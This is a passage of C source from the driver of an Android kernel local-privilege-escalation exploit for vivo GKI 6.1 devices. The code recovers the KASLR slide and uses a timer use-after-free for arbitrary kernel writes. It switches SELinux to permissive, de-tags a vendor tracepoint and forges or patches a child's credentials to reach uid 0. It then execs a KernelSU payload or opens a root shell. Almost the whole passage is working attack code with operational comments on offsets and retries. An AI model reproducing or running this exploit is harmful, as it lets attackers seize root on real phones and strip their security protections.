                vals[nv++] = v;
        }
    }

    {
        static struct
        {
            unsigned long long key;
            unsigned cnt;
        } tabh[4096];
        int k2;

        memset(tabh, 0, sizeof(tabh));
        for (i = 0; i < nv; i++)
            for (j = 0; j < nl; j++)
            {
                unsigned long long sl = vals[i] - ln[j];
                unsigned h;

                if ((sl & 0x1fffffULL) || sl >= 0x8000000000ULL)
                    continue;
                h = (unsigned)((sl >> 21) & 4095);
                for (k2 = 0; k2 < 16; k2++, h = (h + 1) & 4095)
                {
                    if (!tabh[h].cnt)
                    {
                        tabh[h].key = sl;
                        tabh[h].cnt = 1;
                        break;
                    }
                    if (tabh[h].key == sl)
                    {
                        tabh[h].cnt++;
                        break;
                    }
                }
            }
        for (i = 0; i < 4096; i++)
            if (tabh[i].cnt > cnt)
            {
                cnt = tabh[i].cnt;
                best = tabh[i].key;
            }
    }

    {
        int seen[128];

        for (i = 0; i < nv; i++)
            for (j = 0; j < nl; j++)
                if (best && vals[i] - ln[j] == best)
                {
                    int d = 0, k3;

                    for (k3 = 0; k3 < ns; k3++)
                        if (seen[k3] == lnidx[j])
                            d = 1;
                    if (!d && ns < 128)
                        seen[ns++] = lnidx[j];
                }
    }

    logf("[slide] table=%s anchors=%d values=%d best=%#llx votes=%u supported=%d\n",
         tab->name, nl, nv, best, cnt, ns);
    if (cnt >= 8 && ns >= 2)
        return best;
    return 0;
}

int main(int argc, char **argv)
{
    unsigned char *raw;
    int shell_mode = 0, leak_only = 0, ids_only = 0;

    setvbuf(stdout, NULL, _IONBF, 0);
    logf("[main] up pid=%d argc=%d a1=%s\n", getpid(), argc,
         argc > 1 ? argv[1] : "-");
    /* Offline harness channel.  The initrd's init mknods /dev/ic-out as a
     * clone of the console and labels it null_device, which the shell domain
     * may write even while the policy is enforced; redirect both stdio
     * streams there when it exists so the run stays observable.  Absent on
     * the device, where the caller already wired up our stdio. */
    {
        const char *lp = getenv("IC_LOG_PATH");
        int lfd = lp && *lp ? open(lp, O_WRONLY | O_APPEND | O_CLOEXEC) :
                              open("/dev/ic-out", O_WRONLY | O_APPEND | O_CLOEXEC);

        if (lfd >= 0)
        {
            (void)dup2(lfd, 1);
            (void)dup2(lfd, 2);
            if (lfd > 2)
                close(lfd);
        }
    }
    {
        int sr;

        errno = 0;
        sr = setsid();
        /* setsid() returns the new session id (== pid here) on success; the
         * errno printed next to it is only meaningful when sr is -1. */
        logf("[main] setsid rc=%d errno=%d\n", sr, sr < 0 ? errno : 0);
    }

    if (argc > 1 && !strcmp(argv[1], "wait"))
        return wait_child_main(argc > 2 ? argv[2] : "verify");
    signal(SIGHUP, SIG_IGN);
    signal(SIGINT, SIG_IGN);
    signal(SIGTERM, SIG_IGN);
    signal(SIGPIPE, SIG_IGN);

    /* Kernel gate moved below the symbol-table load: a table-driven run
     * (matching build banner + essential geometry) is as valid as a
     * compiled-profile match, and the table is only known after
     * read_syms_file().  Nothing between here and there has side effects
     * beyond reading (kallsyms, anchor tables, the table itself). */

    read_kallsyms();
    if (g_text_runtime)
    {
        unsigned long long sl = g_text_runtime - 0xffffffc008000000ULL;

        if (!(sl & 0x1fffffULL) && sl < 0x8000000000ULL)
        {
            g_slide = sl;
            logf("[ksym] slide=%#llx from _text\n", sl);
        }
        else
            logf("[ksym] implausible _text slide %#llx; ignoring\n", sl);
    }
    /* `core syms <image> [out]` -- parse a boot.img / Image / vmlinux /
     * System.map into the external table the de-tag path reads.  This is the
     * old tool's on-device "parse offsets" flow, ported with ic_syms.c. */
    if (argc > 1 && !strcmp(argv[1], "syms"))
    {
        const char *in = argc > 2 ? argv[2] : NULL;
        const char *out = argc > 3 ? argv[3] : "/data/local/tmp/ic-syms.txt";

        if (!in)
        {
            logf("usage: %s syms <boot.img|Image|vmlinux|System.map> [out]\n",
                 argv[0]);
            return 2;
        }
        return ic_syms_parse_file(in, out, 1) == 0 ? 0 : 1;
    }

    if (argc > 1 && !strcmp(argv[1], "shell"))
    {
        shell_mode = 1;
        g_full_shell = 1;
        g_fake_stage = 1;
    }
    if (argc > 1 && !strcmp(argv[1], "ksu"))
    {
        /* KSU handoff: run the fake-cred endgame and, once the child holds
         * the full-capability cred, exec the App-provided payload command
         * (its ksu_handoff.sh + proof) instead of an interactive shell. */
        g_fake_stage = 1;
        g_exec_payload = 1;
        (void)setenv("IC_EXEC_PAYLOAD", "1", 1);
    }
    if (argc > 1 && !strcmp(argv[1], "physrw"))
    {
        /* Same endgame and handoff as ksu, but the credential switch goes
         * through a pipe_buffer physical-read/write window: the child's
         * real cred is patched in place instead of pointed at a forged
         * one.  Everything before the cred stage (discovery, SELinux
         * permissive, vr de-tag) is identical. */
        g_fake_stage = 1;
        g_exec_payload = 1;
        g_physrw = 1;
        (void)setenv("IC_EXEC_PAYLOAD", "1", 1);
    }
    if (argc > 1 && !strcmp(argv[1], "sites")) {
        setvbuf(stdout, NULL, _IONBF, 0);
        pin(g_cpu);
    logf("[+] pid=%d cpu=%d\n", getpid(), g_cpu);
        dump_sites();
        return 0;
    }
    if (argc > 1 && !strcmp(argv[1], "leak"))
        leak_only = 1;
    if (argc > 1 && !strcmp(argv[1], "ids"))
        ids_only = 1;
    if (argc > 1 && !strcmp(argv[1], "diag"))
    {
        g_fake_stage = 1;
        g_diag = 1;
    }
    if (argc > 1 && !strcmp(argv[1], "fake"))
        g_fake_stage = 1;

    /* 后利用链「仅 permissive」: the App passes the per-chain selection
     * through the environment (IC_POST_CHAIN=full|permissive).  With
     * "permissive" the run stops right after the SELinux stage and the vr
     * de-tag (see the g_post_permissive stop in the ksu/physrw flow). */
    {
        const char *pc = getenv("IC_POST_CHAIN");

        if (pc && !strcmp(pc, "permissive"))
            g_post_permissive = 1;
    }

    raw = malloc(48u << 20);
    if (!raw)
        return 1;

    /* No kallsyms: recover the slide (and the de-tag address) from the
     * per-build anchor table by parking tasks and voting on the trace. */
    if (getenv("IC_FORCE_ANCHORS") ||
        (argc > 1 && !strcmp(argv[1], "anchors")))
    {
        /* Force the anchor vote (offline checks): hide what
         * kallsyms gave us so the vote must stand on its own. */
        g_text_runtime = g_tp_runtime = g_selinux_runtime = 0;
    }
    if (!g_tp_runtime && !g_text_runtime)
    {
        char bid[160];
        const struct ic_anchor_build *tab;

        read_build_id(bid, sizeof(bid));
        tab = anchor_pick(bid);
        g_anchor_table = tab ? tab->name : "none";
        logf("[anchors] build=%s table=%s\n", bid[0] ? bid : "?",
             tab ? tab->name : "none");
        if (tab)
        {
            /* The slide itself comes from the timer call site (see
             * run_plant): only the table's link-time addresses are needed
             * here.  The anchor vote is kept for experiments because
             * sched_blocked_reason is gated by schedstats and does not fire
             * on every build. */
            if (!g_tp_link)
            {
                g_tp_link = tab->link[IC_ANCHOR_N - 4];
                g_selinux_link = tab->link[IC_ANCHOR_N - 3];
                if (!g_init_user_ns_link)
                    g_init_user_ns_link = tab->link[IC_ANCHOR_N - 2];
                /* Exact per-build values from ic_extra_syms_tab win over
                 * the fixed-offset derivation below: the GKI 6.1.157
                 * user_namespace layout differs from the vivo 6.1.145 one
                 * (ctwo A171SUVH.42-20-1: root_user = ns + 0x290,
                 * init_ucounts = ns + 0x1b18, init_groups = ns + 0x15b0),
                 * and read_syms_file only fills empty slots, so a wrong
                 * derivation could never be corrected afterwards. */
                {
                    size_t ei;

                    for (ei = 0; ei < sizeof(ic_extra_syms_tab) /
                                        sizeof(ic_extra_syms_tab[0]);
                         ei++)
                    {
                        const struct ic_extra_syms *xs =
                            &ic_extra_syms_tab[ei];

                        if (strcmp(xs->table, tab->name))
                            continue;
                        if (!g_root_user_link)
                            g_root_user_link = xs->root_user;
                        if (!g_init_ucounts_link)
                            g_init_ucounts_link = xs->init_ucounts;
                        if (!g_init_groups_link)
                            g_init_groups_link = xs->init_groups;
                        break;
                    }
                }
                /* Fallback for tables without an ic_extra_syms entry: the
                 * fake-cred objects live at fixed offsets from init_user_ns
                 * in every vivo build we could verify against an image
                 * (16.1.11.0, 16.2.11, 16.2.12.0, 16.2.20.7/21.1):
                 *   root_user    = ns + 0x298
                 *   init_ucounts = ns + 0x1b48
                 *   init_groups  = ns + 0x15b8
                 * Every anchor table carries init_user_ns, so this covers
                 * builds we never had an image for (deriving a wrong value
                 * only makes prepare_creds fail with ENOMEM, not panic). */
                if (!g_root_user_link && g_init_user_ns_link)
                    g_root_user_link = g_init_user_ns_link + 0x298;
                if (!g_init_ucounts_link && g_init_user_ns_link)
                    g_init_ucounts_link = g_init_user_ns_link + 0x1b48;
                if (!g_init_groups_link && g_init_user_ns_link)
                    g_init_groups_link = g_init_user_ns_link + 0x15b8;
                if (!g_init_cred_link)
                    g_init_cred_link = tab->link[IC_ANCHOR_N - 1];
            }
        }
        if (tab && (getenv("IC_FORCE_ANCHORS") ||
                    (argc > 1 && !strcmp(argv[1], "anchors"))))
        {
            char *atext = malloc(8u << 20);

            if (atext)
            {
                unsigned long long sl = slide_from_anchors(
                    tab, raw, 48u << 20, atext, 8u << 20);

                free(atext);
                if (sl)
                {
                    g_slide = sl;
                    g_tp_runtime = tab->link[IC_ANCHOR_N - 4] + sl;
                    g_selinux_runtime = tab->link[IC_ANCHOR_N - 3] + sl;
                    logf("[anchors] slide=%#llx tp=%#llx selinux=%#llx\n",
                         sl, g_tp_runtime, g_selinux_runtime);
                }
            }
        }
    }
    {
        /* The old tool's generated table (if the user pushed one) wins over
         * the built-in tables: it is the only source for builds we do not
         * ship, e.g. PD2425 / 16.1.17.10. */
        const char *sf = getenv("IC_SYMS_FILE");

        if (!sf || !*sf)
            sf = "/data/local/tmp/ic-syms.txt";
        {
            int sn = read_syms_file(sf);

            logf("[syms] %s -> %d (tp=%#llx selinux=%#llx)\n", sf, sn,
                 g_tp_link, g_selinux_link);
            logf("[syms] have ru=%#llx ns=%#llx uc=%#llx gi=%#llx cred=%#llx"
                 " (rt ru=%#llx ns=%#llx uc=%#llx gi=%#llx cred=%#llx)\n",
                 g_root_user_link, g_init_user_ns_link, g_init_ucounts_link,
                 g_init_groups_link, g_init_cred_link, g_root_user_rt,
                 g_init_user_ns_rt, g_init_ucounts_rt, g_init_groups_rt,
                 g_init_cred_rt);
        }
        /* Debug override for the cred allocation signature the trace scan
         * matches on: when a run logs "kmem_cache_alloc sizes near cred" with
         * a different pair than the table's cred_req, IC_CRED_REQ (and
         * optionally IC_CRED_ALLOC, the slab bucket) re-aims the scan
         * without a new table. */
        {
            const char *e = getenv("IC_CRED_REQ");

            if (e && *e)
            {
                g_geo.cred_req = strtoull(e, NULL, 0);
                logf("[geo] cred_req overridden to %#llx\n", g_geo.cred_req);
            }
            e = getenv("IC_CRED_ALLOC");
            if (e && *e)
            {
                g_geo.cred_alloc = strtoull(e, NULL, 0);
                logf("[geo] cred_alloc overridden to %#llx\n", g_geo.cred_alloc);
            }
        }
    }

    /* `core info` -- App preflight.  Reports whether this build has usable
     * offsets before anything touches the kernel, so the App can ask the
     * user to parse the boot.img first instead of starting a doomed run.
     * Runs before (and exempt from) the kernel gate below: on a foreign
     * kernel the whole point is to report what is missing.
     *     have_core: de-tag + slide sources (kallsyms or anchor table/file)
     *     have_fake: the fake-cred objects the KSU endgame needs
     *     geom:     essential geometry keys present (16 = table-capable)  */
    if (argc > 1 && !strcmp(argv[1], "info"))
    {
        char bid[160];

        read_build_id(bid, sizeof(bid));
        logf("[info] build=%s table=%s have_core=%d have_fake=%d "
             "geom=%d/%d tblbuild=%s\n",
             bid[0] ? bid : "?", g_anchor_table,
             ((g_tp_link && g_selinux_link) ||
              (g_tp_runtime && g_selinux_runtime)) ? 1 : 0,
             ((g_root_user_link && g_init_user_ns_link &&
               g_init_ucounts_link && g_init_groups_link &&
               g_init_cred_link) ||
              (g_root_user_rt && g_init_user_ns_rt && g_init_ucounts_rt &&
               g_init_groups_rt && g_init_cred_rt)) ? 1 : 0,
             g_geo.essential, IC_GEOM_ESSENTIAL,
             g_geo.build[0] ? g_geo.build : "-");
        return 0;
    }

    /* Kernel gate: refuse to run against a kernel neither the compiled
     * profile nor the staged table was derived from.  A mismatch normally
     * fails harmlessly at the timer-call-site match, but a wrong slide
     * would make every write land somewhere random.  A table-driven run
     * needs BOTH a build banner that matches uname and the essential
     * geometry (the fake-cred field offsets etc. the compiled profile
     * would otherwise supply wrongly). */
    {
        const char *allow = getenv("IC_ALLOW_ANY_KERNEL");
        struct utsname un;
        int prof_ok = 0, tbl_ok = 0, have_un;

        have_un = uname(&un) == 0;
        if (have_un)
            prof_ok = strstr(un.release, PROFILE_KERNEL_MATCH) != NULL;
        if (g_geo.build[0] && g_geo.essential >= IC_GEOM_ESSENTIAL)
        {
            tbl_ok = have_un && (strstr(un.release, g_geo.build) != NULL ||
                                 strstr(g_geo.build, un.release) != NULL);
            if (have_un && !tbl_ok)
                logf("[-] staged table build=%s does not match kernel %s\n",
                     g_geo.build, un.release);
        }
        /* The compiled STATIC_* addresses describe the profile's own kernel
         * image.  Whenever the compiled profile does not match uname, the
         * run must derive its slide from the observed timer site (2 MiB
         * low21 rule) and take every link address from the table instead;
         * otherwise a table pre-seeded timer-site key would let the scan
         * find records while run_plant still computed the slide against the
         * profile's link address -- a wrong-slide arbitrary write. */
        if (!prof_ok)
            g_static_ok = 0;
        if (allow)
        {
            logf("[!] IC_ALLOW_ANY_KERNEL set: profile gate bypassed%s\n",
                 g_geo.essential >= IC_GEOM_ESSENTIAL
                     ? " (essential geometry from the staged table)"
                     : (g_geo.keys
                            ? " (WARNING: partial geometry, offsets may be "
                              "guessed)"
                            : " (WARNING: no geometry staged, the slide is "
                              "guessed)"));
        }
        else if (!prof_ok && !tbl_ok)
        {
            if (!have_un)
            {
                logf("[-] uname failed; refusing to run unverified\n");
                return 1;
            }
            logf("[-] kernel %s does not match profile %s (need %s)\n"
                 "    and the staged table does not cover it%s;\n"
                 "    parse this kernel's boot image into a table, or set\n"
                 "    IC_ALLOW_ANY_KERNEL=1 to override\n",
                 un.release, IC_PROFILE_NAME, PROFILE_KERNEL_MATCH,
                 g_geo.build[0] ? "" : " (no table staged)");
            return 1;
        }
        if (tbl_ok && !prof_ok)
            logf("[syms] table-driven run: build=%s (%d off.* keys, "
                 "%d/%d essential)\n",
                 g_geo.build, g_geo.keys, g_geo.essential,
                 IC_GEOM_ESSENTIAL);
    }

    if (argc > 2 && !strcmp(argv[1], "cpu"))
        g_cpu = atoi(argv[2]);

    if (argv[0] && argv[0][0] == '\0')
        _exit(42);

    {
        struct rlimit rl;

        if (!getrlimit(RLIMIT_NOFILE, &rl))
        {
            rl.rlim_cur = rl.rlim_max;
            if (rl.rlim_cur > 65536)
                rl.rlim_cur = 65536;
            (void)setrlimit(RLIMIT_NOFILE, &rl);
        }
    }

    pin(g_cpu);
    logf("[core] built %s %s\n", __DATE__, __TIME__);
    logf("[+] pid=%d cpu=%d\n", getpid(), g_cpu);
    g_t0 = now_ms();
    tmark("start");
    enable_events();
    kick_rss();
    usleep(50000);

    /* Ring expansion: the default trace ring is tiny (7 KB/CPU on this
     * build) and calibrate_base plus all later scan windows read from it
     * directly -- events cycle out before the reader drains the ring.
     * Grow the ring once, verified via read-back with a fallback ladder;
     * discover_page_types() reads the current value as "previous" and so
     * keeps the big ring through every later window.  atexit restores. */
    {
        static const int ring_sizes[] = {16384, 8192, 4096, 2048, 1024, 512};
        int ri;

        g_ring_orig = read_ring_kb();
        for (ri = 0; ri < (int)(sizeof(ring_sizes) / sizeof(ring_sizes[0])); ri++)
            if (set_ring_kb(ring_sizes[ri]))
            {
                logf("[ring] buffer_size_kb=%d (orig=%d)\n",
                     read_ring_kb(), g_ring_orig);
                break;
            }
        if (ri == (int)(sizeof(ring_sizes) / sizeof(ring_sizes[0])))
            logf("[-] ring expansion failed; continuing with default (%d)\n",
                 g_ring_orig);
        atexit(ring_restore);
    }

    {
        int discovered = 0;

        for (int attempt = 1; attempt <= 3; attempt++)
        {
            logf("[+] page event discovery attempt=%d/3\n", attempt);
            if (discover_page_types(raw) == 0)
            {
                discovered = 1;
                break;
            }
            usleep(500000);
        }
        if (!discovered)
        {
            logf("[-] page event discovery failed; no UAF was triggered\n");
            return 1;
        }
    }
    tmark("discover");
    if (ids_only)
        return 0;

    g_base = calibrate_base(raw);
    /* Offline check of the table path: pretend the profile does not match so
     * the derived slide + per-build TP table are exercised. */
    if (getenv("IC_FORCE_TABLE"))
        g_static_ok = 0;
    if (!g_base)
    {
        logf("[-] base calibration failed\n");
        return 1;
    }
    tmark("calibrate");
    prefill_timers(PREFILL_TIMERS);

    pid_t C = -1;
    int go_fd = -1, st_fd = -1;
    unsigned long long R = leak_cred(raw, &C, &go_fd, &st_fd, shell_mode,
                                     &g_child_task);
    if (!R)
    {
        logf("[-] cred leak failed\n");
        return 1;
    }
    tmark("leak");
    logf("[+] child=%d cred=%#llx target=%#llx\n", C, R, R + 8);
    if (leak_only)
    {
        close(go_fd);
        close(st_fd);
        kill(C, SIGKILL);
        waitpid(C, NULL, 0);
        logf("[+] leak-only run complete\n");
        return 0;
    }
    if (g_fake_stage && !g_full_shell && !g_exec_payload &&
        write_ksu_script() != 0)
    {
        /* No usable stage script means no handoff.  Stop before the plants
         * touch anything, and release the blocked child the same way the
         * leak-only path does. */
        close(go_fd);
        close(st_fd);
        kill(C, SIGKILL);
        waitpid(C, NULL, 0);
        logf("[-] stage script not usable; aborting before any plant\n");
        return 1;
    }
    ensure_pool();
    ensure_raw();
    tmark("pool");

    if (!g_fake_stage)
    {
        struct plant_res r;
        int verified = 0, held0 = g_held;

        memset(&r, 0, sizeof(r));
        for (int a = 0; a < 8 && !verified; a++)
        {

            unsigned long uid = ~0UL;
            logf("[+] plant attempt %d/8\n", a + 1);
            memset(&r, 0, sizeof(r));
            run_plant(R + G_CRED_UID_OFF, 1, 0, &r, raw);
            if (!r.ok)
            {
                /* The plant held a zombie: releasing it would walk the
                 * corrupted timer tree, so stop instead of piling more on. */
                if (g_held > held0)
                    park_forever("plant held a zombie");
                continue;
            }
            if (!proc_real_uid(C, &uid) && uid == 0)
            {
                logf("[+] plant verified: child real uid=0\n");
                verified = 1;
                break;
            }
            logf("[!] plant reaped cleanly but write missed (uid=%lu)\n", uid);
        }
        if (!verified)
            park_forever("no verified plant");
        /* defeat_vr only writes __tracepoint_sys_exit.funcs (the task
         * argument is unused since the refactor), so a leaked task_struct is
         * NOT required: on builds whose copy_process call site differs from
         * the profile, task_recs is 0 while the timer site is still known. */
        if (g_static_ok || g_tp_runtime || (g_tp_link && g_slide))
        {
            if (defeat_vr(0, raw))
                park_forever("shell vr de-tag failed");
        }
        else
            logf("[-] shell vr de-tag skipped: no __tracepoint_sys_exit "
                 "address for this build\n");
    }
    else
    {
        struct plant_res fc;

        if (!g_static_ok &&
            !(g_selinux_link && g_root_user_link && g_init_user_ns_link &&
              g_init_ucounts_link && g_init_groups_link && g_tp_link) &&
            !(g_root_user_rt && g_init_user_ns_rt && g_init_ucounts_rt &&
              g_init_groups_rt && g_init_cred_rt &&
              (g_tp_runtime || g_tp_link) &&
              (g_selinux_runtime || g_selinux_link)))
        {
            /* The fake endgame needs the per-build selinux_state / init_*
             * / TP addresses.  Either the profile matches or an external
             * syms table supplies them (0.12.7+). */
            logf("[-] fake path needs per-build addresses; push a syms "
                 "table (ic-syms.txt) or run the shell path\n");
            close(go_fd);
            close(st_fd);
            kill(C, SIGKILL);
            waitpid(C, NULL, 0);
            return 1;
        }
        if (!g_physrw && !g_child_task)
            park_forever("child task not leaked");

        /* SELinux must be Permissive before the child runs anything, and this
         * write is load-bearing -- skipping it was tried and does not work.
         *
         * The child carries the fabricated cred: uid 0, CAP_FULL_SET, and a
         * blob page we filled ourselves.  With SELinux Enforcing it still gets
         * EACCES on /sys/fs/selinux/enforce and its report never reaches the
         * parent (`child report missing (n=0)`), because the forged blob does
         * not land in selinux's slot of the stacked LSM blob.  Permissive is
         * what makes the child able to act at all.
         *
         * The plant also has to come first for a second reason: `g_slide` is
         * derived from the timer allocation site captured during a plant, and
         * defeat_vr() cannot compute the absolute address of
         * __tracepoint_sys_exit without it.
         *
         * THE OFFSET IS state-7, NOT state.  This is measured, not inherited
         * on faith.  rb_erase stores a pointer, so the primitive is an 8-byte
         * zero.  BTF gives the struct head as
         *
         *   +0x0 enforcing(_Bool)  +0x1 initialized(_Bool)  +0x2 policycap[8]
         *
         * Writing at +0 clears `enforcing` AND `initialized`, and
         * selinux_initialized() == false poisons everything: every
         * security_sid_to_context_core() fails ("called before initial
         * load_policy on unknown SID"), zygote aborts each app it forks with
         *
         *   JNI FatalError: selinux_android_setcontext(...) failed
         *
         * and system_server ends up with an empty registry -- `service list`
         * returns "Found 0 services", which from the outside reads as "the
         * KernelSU manager opens and closes itself".
         *
         * state-7 makes the same 8-byte window end exactly at `enforcing`, so
         * `initialized` and `policycap` survive.  The seven bytes at
         * [state-7, state) belong to whatever precedes the struct in .bss;
         * they are clobbered, and the measured cost is nothing observable --
         * the framework came up normally with zero aborts. */
        logf("[+] fake: set SELinux permissive before vr\n");
        g_rel_mode = 1;
        g_rel_static = (g_selinux_link ? g_selinux_link
                                       : SELINUX_STATE_STATIC) - 7;
        g_rel_off = 0;
        /* This plant is a pure race and misses often -- several consecutive
         * cold-boot attempts have been seen to miss it outright.  Every miss is
         * retryable (the target just exec'd before the stale node was
         * reclaimed), so a few more attempts are free.  If even those miss,
         * exit instead of parking: the caller starts a fresh process, which is
         * much faster than a human having to kill a stuck attempt.
         *
         * A successful plant only proves the page was reclaimed; rb_erase may
         * still have written the node's old parent pointer instead of our
         * zero.  Verify the sysfs switch and re-plant when it is still 1 --
         * otherwise the fake chain runs under Enforcing and every
         * fake_cred poke returns uid=-1 (seen on PD2307 16.2.20.3). */
        {
            int ok = 0;

            for (int a = 0; a < 8 && !ok; a++)
            {
                int rc = stage_write_retry(0, 0, "selinux", raw, 1, NULL);
                const char *ge = getenforce_now();

                if (rc < 0)
                    park_forever("selinux write held a zombie");
                /* "?" means selinuxfs is unavailable (offline harness, or a
                 * kernel without SELinux): keep the old behaviour and go on.
                 * Only a readable 1 is a real miss. */
                if (rc == 0 && strcmp(ge, "Enforcing") != 0)
                    ok = 1;
                else
                    logf("[!] SELinux still %s after plant (rc=%d); retrying\n",
                         ge, rc);
            }
            if (!ok)
            {
                logf("[!] SELinux write never took effect; exiting for a "
                     "fresh attempt\n");
                return 1;
            }
        }
        g_rel_mode = 0;
        logf("[+] SELinux permissive set; getenforce=%s\n", getenforce_now());
        tmark("selinux");
        /* 0.19: this used to be a blind sleep(10) -- 10 s out of a ~45 s run.
         * The state-7 write is now verified above, the next step (vr de-tag)
         * does not read selinux at all, and the write is a plain coherent
         * store.  No settle by default; IC_SELINUX_WAIT_MS restores one for
         * a build that turns out to need it. */
        {
            long wait_ms = 0;
            const char *ev = getenv("IC_SELINUX_WAIT_MS");

            if (ev && *ev)
            {
                long v = atol(ev);

                if (v >= 0 && v <= 30000)
                    wait_ms = v;
            }
            logf("[+] settle %ld ms before vr de-tag\n", wait_ms);
            usleep((useconds_t)wait_ms * 1000);
        }
        tmark("selinux_wait");

        if (defeat_vr(g_child_task, raw))
            park_forever("vr de-tag failed");
        tmark("vr");
        if (g_post_permissive)
        {
            /* IC_POST_CHAIN=permissive (后利用链「仅 permissive」): the flip
             * itself was the objective -- stop here.  No cred endgame, no
             * ksud handoff, nothing installed.  The vr de-tag above stays
             * in: this process and the parked child (which exits once our
             * pipes close) must not run the sys_exit probe on the way
             * out, and a clean exit keeps the attempt retryable. */
            logf("[+] post-chain permissive-only: SELinux is permissive; "
                 "stopping (no endgame, no handoff)\n");
            tmark("done");
            return 0;
        }
        if (g_physrw)
        {
            /* Utilization-path variant: swap the fake-cred plant for the
             * pipe physical-read/write window.  The child's REAL cred is
             * patched in place (no forged object, no task->cred pointer
             * swap); the window is validated against the staged magic
             * page and the cred's own uid block before anything is
             * written. */
            if (run_physrw_endgame(R, go_fd, st_fd, raw))
                /* Exit code 2 keeps the partial success observable: the
                 * SELinux flip and the vr de-tag DID land, only the pipe
                 * window did not.  The App reports that as a retryable
                 * endgame failure instead of a full chain failure. */
                park_exit(2, "pipe-physrw endgame failed");
            tmark("physrw");
        }
        else
        {
        memset(&fc, 0, sizeof(fc));
/*
 * The self-parent erase takes the RB_EMPTY_NODE WARN; this profile's
 * panic_on_warn is 0.  The sysctl is only readable after SELinux is
 * off, so the WARN cannot be gated before this plant.
 *
 * Point task->cred at the reclaimed page.  The fake cred starts at
 * the stale node address; rb_erase dirties uid/gid with the target,
 * so one zero write repairs them.
 */
{
    {
        /* The fake plant re-points task->cred at the reclaimed page.  A
         * clean reap does not prove that erase ran with our payload, and a
         * missed plant leaves the child on its original cred, so compare the
         * child's real uid with ours: once the pointer is replaced, uid is
         * the high half of V+0x78 (0xffffff80 on this VA layout), never the
         * caller's uid.  Retry until the swap is visible. */
        unsigned long self_uid = (unsigned long)getuid();
        int planted = 0;

        for (int a = 0; a < 8 && !planted; a++)
        {
            int rc = stage_write_retry(g_child_task + G_TASK_CRED, 2,
                                       "fake_cred", raw, 1, &fc);

            if (rc < 0)
                park_forever("fake cred write failed");
            if (rc > 0)
                continue;
            {
                int cuid = -1, ceuid = -1;
                int pr = poke_child(go_fd, st_fd, 'P', &cuid, &ceuid);

                if (pr == 0 && (unsigned long)cuid != self_uid)
                    planted = 1;
                else if (pr != 0)
                {
                    /* Failure path only: poke failed means the child is
                     * gone, so the remaining retries would all be wasted. */
                    logf("[!] child stopped responding after fake cred write; "
                         "aborting\n");
                    break;
                }
                else
                    logf("[!] fake cred plant missed (child uid=%d); retrying\n",
                         cuid);
            }
        }
        if (!planted)
        {
            /* No stale node is held by the retryable misses, so the blocked
             * child can be cleaned up. */
            logf("[!] fake cred retry exhausted without a plant; cleaning up\n");
            close(go_fd);
            close(st_fd);
            kill(C, SIGKILL);
            waitpid(C, NULL, 0);
            for (int i = 0; i < g_pool_n; i++)
            {
                close(g_pool[i][0]);
                close(g_pool[i][1]);
            }
            return 1;
        }
    }
}
        tmark("fake_cred");
        if (!g_slide)
            park_forever("no KASLR slide");
        logf("[+] fake cred A=%#llx selinux_state=%#llx\n", fc.A,
             g_rel_static ? g_rel_static + 7 : SELINUX_STATE_STATIC + g_slide);
        /* The fake cred lives on the stale timer node itself, so its usage
         * and uid fields overlap rb_node.__rb_parent_color: the plant writes
         * V+0x78 there, which leaves uid holding the pointer's high half on a
         * build whose cred starts with a 4-byte usage (PD2571 starts with an
         * 8-byte one and its uid lands past the qword).  Zeroing uid+gid is
         * still enough, but a missed erase leaves uid = -128, so verify the
         * child's real uid and re-fire. */
        {
            int fixed = 0;

            for (int a = 0; a < 8 && !fixed; a++)
            {
                int cuid = -1, ceuid = -1;
                int rc = stage_write_retry(fc.A + G_CRED_UID_OFF, 0,
                                           "fake_uid", raw, 1, NULL);

                if (rc < 0)
                    park_forever("fake uid fix held a zombie");
                if (rc > 0)
                    continue;
                {
                    int pr = poke_child(go_fd, st_fd, 'P', &cuid, &ceuid);

                    if (pr == 0 && cuid == 0)
                        fixed = 1;
                    else if (pr != 0)
                        park_forever("child gone after fake_uid");
                    else
                        logf("[!] fake uid write missed (uid=%d); retrying\n",
                             cuid);
                }
            }
            if (!fixed)
                park_forever("fake uid fix failed");
            /* The fake node rb_left overlaps cred+0x10 (sgid/euid on a build with a
             * 4-byte usage), so euid still holds the high half of the target
             * pointer.  Zero it too, or the child wakes with a bogus effective uid. */
            for (int a = 0; a < 8; a++)
            {
                int cuid = -1, ceuid = -1;
                int rc = stage_write_retry(fc.A + G_CRED_UID_OFF + 0x10, 0,
                                           "fake_euid", raw, 1, NULL);

                if (rc < 0)
                    park_forever("fake euid fix held a zombie");
                if (rc > 0)
                    continue;
                {
                    int pr = poke_child(go_fd, st_fd, 'P', &cuid, &ceuid);

                    if (pr == 0 && ceuid == 0)
                        break;
                    if (pr != 0)
                        park_forever("child gone after fake_euid");
                }
                if (a == 7)
                    park_forever("fake euid fix failed");
            }
        }
        }
    }
    tmark("fake_uids");
    logf("[+] cred writes landed, waking child\n");

    if (write(go_fd, g_fake_stage ? "G" : "A", 1) != 1)
        logf("[!] child wake write failed\n");
    tmark("wake");
    if (g_fake_stage)
    {
        /* G also produces one 8-byte peek reply; consume it, or it gets
         * glued in front of the child report and the magic check fails. */
        struct pollfd pf = {.fd = st_fd, .events = POLLIN};
        int st[2];

        if (poll(&pf, 1, 2000) > 0)
            (void)read(st_fd, st, sizeof(st));
    }
    close(go_fd);

    {
        struct child_report rep;
        struct pollfd pf = {.fd = st_fd, .events = POLLIN};
        ssize_t rn = -1;

        if (poll(&pf, 1, 10000) > 0)
            rn = read(st_fd, &rep, sizeof(rep));
        close(st_fd);
        if (rn == (ssize_t)sizeof(rep) && rep.magic == CHILD_MAGIC)
        {
            logf("[+] child report uid=%d euid=%d setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
                 rep.uid, rep.euid, rep.setuid_ret, rep.setuid_errno,
                 rep.ruid, rep.reuid, rep.rsuid);
            /* rep.euid is the snapshot taken at wake, before setuid(0); the
             * post-setuid effective uid is rep.reuid.  Requiring rep.euid==0
             * made every successful shell run report failure. */
            if (rep.uid == 0 && rep.setuid_ret == 0 && rep.reuid == 0)
                g_root_ok = 1;
            else
                logf("[!] child did not reach root "
                     "(uid=%d euid=%d setuid=%d resuid=%d/%d/%d)\n",
                     rep.uid, rep.euid, rep.setuid_ret,
                     rep.ruid, rep.reuid, rep.rsuid);
        }
        else
        {
            logf("[!] child report missing (n=%zd)\n", rn);
        }
    }
    tmark("report");

    {
        int st = 0;

        if (waitpid(C, &st, 0) == C)
            logf("[+] child exit status=%#x\n", st);
    }
    tmark("payload");
    if (g_held == 0)
        logf("[+] success condition met: all exploit plants were reclaimed\n");
    else
